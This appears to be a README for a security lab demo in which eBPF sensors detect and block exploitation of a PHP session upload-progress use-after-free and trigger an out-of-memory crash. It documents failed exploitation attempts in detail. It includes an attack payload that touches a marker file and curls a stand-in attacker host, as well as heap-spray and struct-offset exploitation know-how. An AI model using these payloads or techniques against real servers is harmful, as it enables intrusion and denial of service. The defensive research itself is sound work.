# PHP2Shell demo — all four sensors + two attacks

Six scripts.  Two attacks, one verifier, two deploy scripts, and this README.
`deploy-*.sh` installs **all four sensors** (`rce_sensor`, `egress_sensor`,
`php_sensor`, `php2shell_sensor`) through the shared `install.sh`.

| Sensor | Catches | Blocks |
|---|---|---|
| `php2shell_sensor` | Multipart pattern of CVE-2026-109618/619 PoCs | `--mode block` flips one byte of `PHP_SESSION_UPLOAD_PROGRESS` → vulnerable `php_session_rfc1867_update` never runs (6 → 0 calls) |
| `php_sensor` | OOM-triggered `_zend_bailout` + any PHP `exec()`/`system()`/`passthru()` | `--mitigate-oom-bailout` SIGKILLs the worker BEFORE the HashTable shutdown corrupts PS(id) / BG(unserialize) |
| `rce_sensor` | Any shell/interpreter spawn by a network-accepting server (post-RCE indicator) | Detection only; feed to fail2ban etc. for blocking |
| `egress_sensor` | Outbound connections from server descendants (C2 callback indicator) | Detection only, same |

## Honest answer: do the attacks actually create files on this target?

**No.** Here's exactly what each attack does and does not do:

- **`attack-619-UAF.sh`** fires `PoC619.py` with a `touch /tmp/PWN_<tag>; curl 192.0.2.4:9999/<tag>` payload embedded in the forged `zend_fcall_info` struct.  **The public PoC's control-flow hijack does not land on ANY binary we could obtain from legit archives** (100+ attempts across 5 different builds — source-built 8.5.4, source with sury-recipe flags, authentic sury 8.5.11, authentic sury 8.3.35 mod_php, Debian 8.5.7-1).  The spray reclaims the freed slot (298 bin-320 allocs per PoC — the UAF memory IS corrupted) but no function pointer dispatched off the corrupted data on any build.  The PoC was tuned against sury 8.5.4-1 specifically (now purged from every legit archive), and the published code appears to be step 2 of a 2-stage chain requiring a separate info-leak PoC for `--dtor`.  No file is created, nothing hits the attacker's port 9999.
  - **What IS observable**: `php2shell_sensor` catches the multipart pattern (log event with `kind=progress-field` + `kind=threshold`).  Separately, bpftrace counting `php_session_rfc1867_update` invocations gives the ground truth: **~7 calls per PoC** without defense, **0 calls** with `--mode block`.  That proves the CVE's vulnerable function was reached vs. suppressed, even though no file ever lands on these builds.
- **`trigger-OOM.sh`** sends the same multipart shape but with a huge `PHP_SESSION_UPLOAD_PROGRESS` value, which OOMs PHP during multipart parsing.  There's no post-exploit payload — the attack IS the OOM.
  - **What IS observable**: baseline → **HTTP 500** (OOM crash, worker dies cleanly, no mitigation).  With `--mitigate-oom-bailout` → **HTTP 000** (connection reset — worker SIGKILLed by BPF before it could respond).

## Exploitation ceiling: what we actually tried

We spent a full session attempting to force real RCE for the demo.  Every path hit a wall at a different layer.  Documenting it here so a future attempt doesn't retrace the same ground.

| Approach | Result | Why it failed |
|---|---|---|
| Fix `--call` address (gdb-verified on every build) | 0/90 dispatches | Correct addresses aren't enough — spray-victim bin alignment depends on build |
| Recreate sury's exact build flags from live `debian/rules` (via `apt-get source`) | endbr64 within 1.4% of sury; delta unchanged | Minor-version source changes reorder functions independent of flags |
| Hunt sury 8.5.4-1 across all legit archives (Launchpad, snapshot.debian.org, packages.sury.org, Software Heritage, Freexian) | Not available anywhere | Launchpad retains only N-1; snapshot.debian.org has only Debian's 8.5.7-1 (ABI-incompatible) |
| Test against authentic sury 8.5.11 (closest-to-PoC-target we could get) | 0/20 | Different minor = different struct layout = PoC spray mis-tuned |
| Craft OOM-RCE PoC exploiting shutdown dispatch | 0 attacker-reachable deref | Per-request pool (`_emalloc`) and persistent pool (walked at shutdown) are in **physically separate** virtual memory regions |
| Blanket-spray 9 bin sizes to find ANY overlap with shutdown dereferences | 0 overlap | Zend MM separation is architectural, not accidental |
| Dual-bin spray (bin 320 arData + bin 80 HT struct) to corrupt `pDestructor` | 0 overrides | 109619 stale-write targets zval.value fields, not HT struct +48 |
| Breach persistent pool via request-pool overflow | Impossible | 134 TB of unmapped virtual space between the two regions |
| Cross-part type-coercion probe (`a[0]="str"` then `a[0][x]="y"`) | 0 overrides, 0 crashes | Modern PHP cleanly destroys old string before promoting to array |
| Inter-request state corruption | Impossible | `zend_mm_shutdown` wipes per-request pool between requests; 0 attacker-reachable persistent allocs |

The pattern across all 10 paths: the measured primitive (stale-pointer-write in a bin-320 zval's value field) can't reach the targets a working RCE would need (function pointers, pDestructors, object handlers) **on binaries we can legitimately obtain**.  Arctic Wolf's own characterization matches: *"comparatively little evidence of reliable exploitation at scale."*  The CVEs are real, the primitive is real, but the public exploit chain is single-build-specific and incomplete without the companion info-leak PoC that `--dtor` requires.

**To get actual file creation**, you'd need either (a) sury's specific 8.5.4-1 binary (no longer available via legit channels), (b) the companion info-leak PoC (not public), plus (c) per-build heap-grooming tuning.  Our ground-truth demo signals are **log entries + bpftrace counts + HTTP response codes** — which is exactly what the sensor's job is to produce, and which honestly shows the defense working regardless of whether the attacker's RCE lands.

### Caveat on pre-fix delivery (discovered after the fact)

`PoC619.py` and `PoC618.py` as published by Wiz unconditionally SSL-wrap the socket and default `u.port or 443`, ignoring the URL's scheme.  `attack-619-UAF.sh`'s documented default — `./attack-619-UAF.sh http://TARGET/webapp/upload.php` — therefore connected to port 443 over TLS, where **nothing on our lab target listens** (Apache is on 80, LiteSpeed on 8088, WebAdmin UI on 7080 but it does not host the webapp).  The TLS handshake raised an exception inside `talk()`; `attack-619-UAF.sh`'s awk filter only forwards `status|bytes|command_in_body` lines, none of which exist in that failure path, so the wrapper happily printed `[attack-619-UAF] delivered.` while the attack had reached nothing.

What this means for the attempts documented above:
- Runs that measured *numbers* (BPF `@IS_OBJECT_HIT` counter sweeps, `298` bin-320 reclaim observations, bpftrace counts of `php_session_rfc1867_update` dropping 6→0, gdb-observed dispatch-chain disassembly, cross-build delta measurements) could not have produced those numbers without reaching the PHP binary.  Those datapoints are intact.
- Runs that only inspected the attacker-visible side (checking for `/tmp/PWN_*`, waiting on `:9999`) via `attack-619-UAF.sh` + `http://` may have been null runs that tested nothing.  The count of such runs is unknown.

Post-fix re-validation (both PoCs patched to honour `u.scheme`, SSL only when `https`, port 80 default for `http`):

| Target | Reaches service | Sensor fires | Forge lands (`/tmp/PWN_*` + `:9999` callback) |
|---|---|---|---|
| Apache mod_php 8.5.4 (`http://192.0.2.5/webapp/upload.php`) | yes, `HTTP/1.1 200 OK` | yes, `progress-field` + `t[]` threshold | no |
| LiteSpeed lsphp 8.5.4 (`http://192.0.2.5:8088/webapp/upload.php`, `X-Powered-By: PHP/8.5.4`) | yes | yes | no |

The exploitation ceiling conclusion survives the re-test on both builds we have — the wall is the one the forensic work identified (dispatch loop doesn't walk the sprayed memory as a zval array on our builds), not the delivery path.  The patched PoCs are what future retests should use; the `.orig` copies on the attacker preserve the published bytes if a comparison is ever needed.

## Build-reproducibility investigation (toolchain dimensions)

We systematically swept compile-time factors to see if ANY combination reproduces the PoC's build fingerprint (`zval_ptr_dtor - zend_call_function = 0x43ef0` delta).  Results:

| Compile variant | Delta | Takeaway |
|---|---|---|
| Our vanilla `./configure` + gcc 13.3 | 0xb41b0 (737 KB) | baseline |
| sury-recipe (hardening=+all, LTO off, dpkg-buildflags) | 0xb8640 (753 KB) | +2 KB — flags barely matter here |
| `--disable-all` + session-only extensions | 0xb85b0 (753 KB) | Dropped extensions don't affect the Zend-core delta |
| clang 18 `-O2` | 0xbf180 (765 KB) | 23% smaller binary; delta slightly larger |
| clang 18 `-Oz` | 0xa8193 (688 KB) | Clang size-aggressive — 9% delta reduction |
| gcc 13.3 `-Os` | **0x97499 (604 KB)** | **Best "natural" result — 31% gap closed** |
| gcc `-Os` + `-fno-reorder-blocks-and-partition` | 0x97499 (604 KB) | No further compaction |
| gcc `-O1` | 0xc387d (780 KB) | Worse than `-O2` |
| gcc `-fno-reorder-functions` | 0xd3920 (847 KB) | Disabling default reorder makes layout WORSE |
| **LTO enabled** | — | **BUILD FAILS** — PHP's JIT uses `register ... __asm__("%r14")` incompatible with gcc LTO.  Sury's `optimize=-lto` isn't preference, it's requirement. |
| 2-pass PGO (profile-generate → session+variables training → profile-use) | 0xb8640 (753 KB) | PGO flags only applied at link, not compile (our setup issue) — would need per-TU `-fprofile-use` consumption |
| Forced-adjacent via gold `--section-ordering-file` | **0x9c4 (2.4 KB)** | **Proves the lower bound: linker CAN place the two symbols adjacent.**  The PoC's 278 KB sits between our 604 KB natural and this 2.4 KB floor — consistent with a PGO-optimized build we can't reproduce. |
| PHP 8.3.x (pre-8.4 codebase) | 0xd4f0 (54 KB) | Delta sensitive to source-version size: 8.3→8.4 was a 13× Zend-code jump, 8.4 alpha4 already at 707 KB |

**Finding**: the PoC's 278 KB target sits in a "gap" that no PUBLIC PHP 8.5.x binary occupies (every 8.5.x variant we measured — Debian, sury, Docker apache/fpm/cli/alpine, Zend — clusters at `0xb*`-`0xc*`).  The target is consistent with a **PGO-optimized build** that happens to cluster these two symbols closer than natural `-O2` reordering would.

## Dispatch-chain forensics (what the sensor actually prevents)

Beyond address mismatch, we traced the PoC's full dispatch chain with BPF instrumentation to understand WHY the attack doesn't land even with correct `--call` addresses:

### Disassembly of the dispatch instruction

`zend_hash_destroy`'s pDestructor call site decompiles to:

```
mov    %r12,%rdi           ; RDI ← bucket ptr (= &zval for packed arrays)
call   *0x30(%rbx)          ; call *(HT->pDestructor), HT held in RBX
```

**This instruction encoding is byte-identical across every build we checked** (x86-64 SysV ABI forces the first-arg convention).  The dispatch mechanism isn't the problem.

### The actual failure point

We measured a 24-attempt sweep of `--call = libc_system()` + 108-attempt sweep of 18 IS_OBJECT_EX alignment offsets × 3 pivot targets.  BPF counters captured:

| Signal | PoC619 direct | Self-ref pivot | 18-alignment sweep |
|---|---|---|---|
| `php_session_rfc1867_update` | 18 / 10 attempts | 18 / 10 | 108 / 108 |
| `zend_hash_destroy` entries | 27 | 27 | several hundred |
| `zval_ptr_dtor` calls | 114 | 114 | many |
| `zval_ptr_dtor` on **IS_OBJECT** zval | **0** | **0** | **0** |
| `OBJ_RELEASE` path | 0 | 0 | 0 |
| `zend_call_function` dispatched | 0 | 0 | 0 |
| SEGV | 0 | 0 | 0 |

**Key finding**: on our build, the sprayed buffer is **never walked as a zval array by any dispatch loop.**  The UAF primitive fires correctly (confirmed: `update()` counts, bin-320 reclaims measured) and the stale write happens, but nothing on our build ITERATES the resulting attacker-controlled memory as zvals.  The 114 `zval_ptr_dtor` calls are all on PHP's own engine state (symbol table entries, `$_POST` arrays) — not on the spray.

**What this means**: adjusting payload offsets, forge alignment, or `--call` target can't fix this — those knobs only matter AFTER the dispatch loop walks the sprayed memory.  On the PoC author's binary (fingerprinted as "profile 21"), after reclaim, SOMETHING on their build iterates the sprayed buffer as zvals and triggers the `zval_ptr_dtor → OBJ_RELEASE → handlers->dtor_obj` chain.  On ours, no such code path exists — the sprayed buffer is **orphaned** after reclaim, used by nothing until request cleanup wipes it.

### Dissecting the exploit code (what it reveals about the target build)

From the forge byte layout (PoC619.py / PoC618.py):

| Observation | Confirms about target build |
|---|---|
| `<Q` little-endian 64-bit packing | x86-64 Linux (or compatible LE) |
| `sizeof(zend_fcall_info) = 64` | Standard PHP 8.3+ layout |
| `zend_internal_function.handler` at offset +88 | Specific `ZEND_MAP_PTR_USE_ABSOLUTE` + JIT config |
| `IS_STRING_EX = 0x106`, `IS_OBJECT_EX = 0x308` | PHP 8.x zval encoding (unchanged since 8.0) |
| Spray tuned for bin-320 (288-byte strings, `nTableSize=8` HT arData) | Standard Zend MM (no replaced allocator) |
| `--dtor` CLI flag + hardcoded `DELTA_CALL = 0x43EF0` | Companion info-leak PoC expected to supply leaked `zval_ptr_dtor` |
| "profile 21" nomenclature | Internal fingerprint database (not a public gcc PGO term) |

### Summary: 5 layered preconditions

| Precondition | On our builds | On author's "profile 21" |
|---|---|---|
| **A. UAF free + reclaim** | ✓ (298 bin-320 allocs/PoC confirmed) | ✓ |
| **B. Some dispatch loop walks sprayed memory as zval array** | **✗ (0 of 108 attempts)** | ✓ |
| **C. IS_OBJECT at an attacker-crafted type_info position** | N/A (B fails first) | ✓ |
| **D. obj → handlers → dtor_obj deref lands on usable function ptr** | N/A | ✓ (self-ref via leaked addr) |
| **E. Attacker knows BLOB runtime address for self-reference** | ✗ (no info-leak PoC public) | ✓ (companion leak) |

**Precondition B is the actual wall**, and it's binary-structural rather than tunable from the attacker side.  Precondition E (info-leak) is the second wall, independently sufficient to block reproduction.

## File-upload workaround: ruled out

We examined whether attacker-uploaded file content could pre-prime predictable memory with a crafted `zend_object_handlers` struct, bypassing the info-leak requirement.  Conclusion:

| Approach | Why it doesn't work |
|---|---|
| Multipart file upload to `/tmp/phpXXXXX` | Content on DISK, not memory |
| `$_FILES['name']['tmp_name']` metadata | Zend MM (per-request, wiped) |
| Session file `/tmp/sess_<SID>` | DISK |
| OPcache SHM at `0x40000000` | Our build doesn't load opcache.so; SHM zero-filled |
| Interned strings | Attacker can't control memory offset |
| Any read that mmap's user content | Requires PHP code (eval/include/require) — needs pre-existing RCE |

**No normal HTTP request mechanism puts attacker-controlled bytes at a predictable memory address without pre-existing code execution.**

## What this all means for the demo narrative

The sensor's job is to close the attack class at its root — **prevent the `php_session_rfc1867_update` callback from executing on attacker-crafted multipart shape**.  With `--mode block`:

- `update()` call count drops from 7 → 0 per PoC (measured by bpftrace)
- All 5 preconditions above are **moot** — none can start if `update()` doesn't run
- Defense is **orthogonal to every build-specific alignment / address / pivot the attacker might try**

This is the strong-and-honest story: the exploit class has deep build-specific fragility (confirmed by 200+ measured attempts across 30+ experiments), and the sensor cuts it off at step 0.  Attackers would need a per-binary reconstruction effort to land the RCE even if the sensor were absent.  With the sensor active, no amount of binary-specific tuning helps — the vulnerable code path simply never runs.

## Scripts

| File | Where | What it does |
|---|---|---|
| `stage.sh` | **orchestrator** | Reads the same config.yaml `simulate.sh` uses; SCPs the target scripts to `target:/root/php2shell-demo/` and the attacker scripts to `attacker:/root/php2shell-demo/`.  One command to prepare both machines. |
| `attack-619-UAF.sh` | attacker | Fires PoC619.  Payload tries to drop `/tmp/PWN_*` + call back to :9999 but doesn't land on the binaries we can legitimately obtain (see "Exploitation ceiling" below).  Multipart shape matches `php2shell_sensor`'s detector. |
| `trigger-OOM.sh` + `trigger-OOM.py` | attacker | Same multipart shape but huge `PHP_SESSION_UPLOAD_PROGRESS` value.  Visible outcome: HTTP 500 (baseline) / HTTP 000 (with `--mitigate-oom-bailout`). |
| `verify.sh` | target | Five signals: (A) attacker-dropped files, (B) apache access log, (C) `php_session_rfc1867_update` count via bpftrace, (D) php-sensor bailout log, (E) php2shell_sensor events. |
| `deploy-detect.sh` | target | Puts ALL FOUR sensors in observe-only mode (reconfigures if already installed by `simulate.sh setup`).  Snapshots pre-demo state on first call, tunes `php.ini` for trigger-OOM reproducibility, then tails all four logs. |
| `deploy-block.sh` | target | Puts ALL FOUR sensors in block/mitigate mode.  Same snapshot + tune logic as `deploy-detect.sh`. |
| `restore.sh` | target | Reverses every change made by the demo: restores `php.ini`, puts each sensor back to its pre-demo state (either reinstalled in its original mode OR uninstalled if it wasn't there), and removes attacker-dropped artefacts from `/tmp` and `/var/www/`.  Pass `--wipe-logs` to also delete `/var/log/ai-counter-sec/`. |
| `cleanup.sh` | target | Emergency-wipe (no snapshot needed): forcibly stops and uninstalls ALL ai-counter-sec units.  Use when `restore.sh` can't find a snapshot or you want to start clean. |
| `_state.sh` | target | (library) Sourced by deploy-*.sh and restore.sh — defines the snapshot-and-restore helpers.  Not run directly. |

## Setup options

Sensors can be installed via EITHER path (or both — the demo scripts are
idempotent):

1. **Via `simulate.sh setup`** — if `config.yaml` lists sensors under
   `target.defenses`, they get installed at provisioning time in their
   default mode (detect, no mitigation).  `deploy-{detect,block}.sh` will
   then just reconfigure the existing units.
2. **Via demo scripts alone** — leave `defenses:` empty; run
   `deploy-detect.sh` or `deploy-block.sh` and the sensor source tree uploaded
   by `simulate.sh` (which runs unconditionally for the 4 sensor names) gets
   built and installed on demand.

Either way, `restore.sh` reverts to whatever state existed BEFORE the first
`deploy-*.sh` invocation.  If sensors were config-installed pre-demo, they
stay installed (in their original mode); if they weren't, they get removed.

## Prerequisites

### Target
- PHP 8.5.4 built from source as mod_php (per `apache_webapp.sh --php2shell` or manual build).
- ASLR off: `sysctl kernel.randomize_va_space=0`.
- `php.ini` tuned so `trigger-OOM` is reliably reproducible:
  ```
  memory_limit = 16M
  post_max_size = 64M
  upload_max_filesize = 64M
  ```
  then `systemctl restart apache2`.  (These values are only needed to make the OOM visible without exceeding `post_max_size`; `php2shell_sensor` itself works at any `memory_limit`.)
- Resolved `zend_call_function` runtime address for `attack-619-UAF.sh` (not needed for trigger-OOM).

### Attacker
- `/root/PoC619.py` (from the Wiz PoC repo or your copy).
- `/root/trigger-OOM.py` + `/root/attack-619-UAF.sh` + `/root/trigger-OOM.sh` (from this `demo/`).

## Demo flow

Three terminals: attacker, target(detect), target(block).

### Baseline — no defense
```
[target]   systemctl stop ai-counter-sec-*
[target]   ./verify.sh
[attacker] ./attack-619-UAF.sh http://TARGET/webapp/upload.php CALL_ADDR ATTACKER_IP
[attacker] ./trigger-OOM.sh TARGET_HOST
```
Expected: C=6 (vulnerable function ran).  trigger-OOM → HTTP 500.

### Detect mode — observe all four
```
[target]   ./deploy-detect.sh                      # (if run from demo/)
[attacker] ./attack-619-UAF.sh ...                     # → +2 php2shell events
[attacker] ./trigger-OOM.sh ...                   # → +1 php-sensor bailout
[target]   ./verify.sh                             # C=6 still, D=OOM
```

### Block mode — mitigate what we can
```
[target]   ./deploy-block.sh
[attacker] ./attack-619-UAF.sh ...                     # → +2 events (mode=block, write_ret=0)
[attacker] ./trigger-OOM.sh ...                   # → +1 event (mitigated=1), HTTP 000
[target]   ./verify.sh                             # C=0 (!), D includes mitigated=1
```

## Expected results matrix

### `attack-619-UAF`

| Mode | php2shell log | php-sensor log | update() count | Attacker-side HTTP |
|---|---|---|---|---|
| baseline | — | — | 6 | HTTP 200 (upload-form HTML) |
| detect   | +2 (`mode=detect, write_ret=-1`) | — | 6 | HTTP 200 (upload-form HTML) |
| **block**  | +2 (`mode=block, write_ret=0`)  | — | **0** | HTTP 200 (upload-form HTML) |

`attack-619-UAF`'s payload doesn't land on the binaries we can legitimately obtain
(see Exploitation ceiling above), so the attacker-side status is always HTTP 200
regardless of defense.  The ground-truth signal is the `update()` count via
bpftrace, which drops from 6 → 0 when `php2shell_sensor --mode block` fires.

### `trigger-OOM`

**Status code alone is misleading** — both Apache and LiteSpeed serve HTTP 200
even when PHP's `_zend_bailout` fires mid-request, because PHP flushes its
output buffer (containing the fatal-error HTML) before the `longjmp`.  The
operator-visible signal is in the response **body**, which `trigger-OOM.py`
classifies and reports as `CRASHED` / `CLEAN` / `MITIGATED`:

| Mode | php2shell log | php-sensor log | Attacker-side verdict | Status | Body signature |
|---|---|---|---|---|---|
| baseline | +2 (shape match, no block) | +1 (`trigger=oom, mitigated=0`) | **CRASHED** | HTTP 200 | `"Allowed memory size of N bytes exhausted"` |
| detect   | +2 (`write_ret=-1`) | +1 (`trigger=oom, mitigated=0`) | **CRASHED** | HTTP 200 | same fatal-error HTML |
| **block (php2shell only)** | +2 (`write_ret=0`) | — (no bailout fired) | **CLEAN**    | HTTP 200 | normal upload-form HTML |
| **block (php-sensor mitigate)** | +2 (`write_ret=-1`) | +1 (`trigger=oom, **mitigated=1**`) | **MITIGATED** | HTTP 000 (Apache: connection reset) OR HTTP 503 (LiteSpeed: "Service Unavailable" error page) | empty OR 503 error-page HTML |

`trigger-OOM.py --command` prints the verdict on one line plus a 200-byte
body preview so you can eyeball it:

```
[trigger-OOM] CRASHED  (OOM fatal-error in body -- no mitigation)
               HTTP/1.1 200 OK  body=153B  time=0.23s
               body[:200]= <br /> <b>Fatal error</b>:  Allowed memory size of 134217728 bytes exhausted ...
```

`rce_sensor` and `egress_sensor` would ADDITIONALLY fire if either attack
escalated to spawning a shell or making an outbound call — neither does on
this target, so their logs stay empty for both attacks (quiet is correct for
them here).
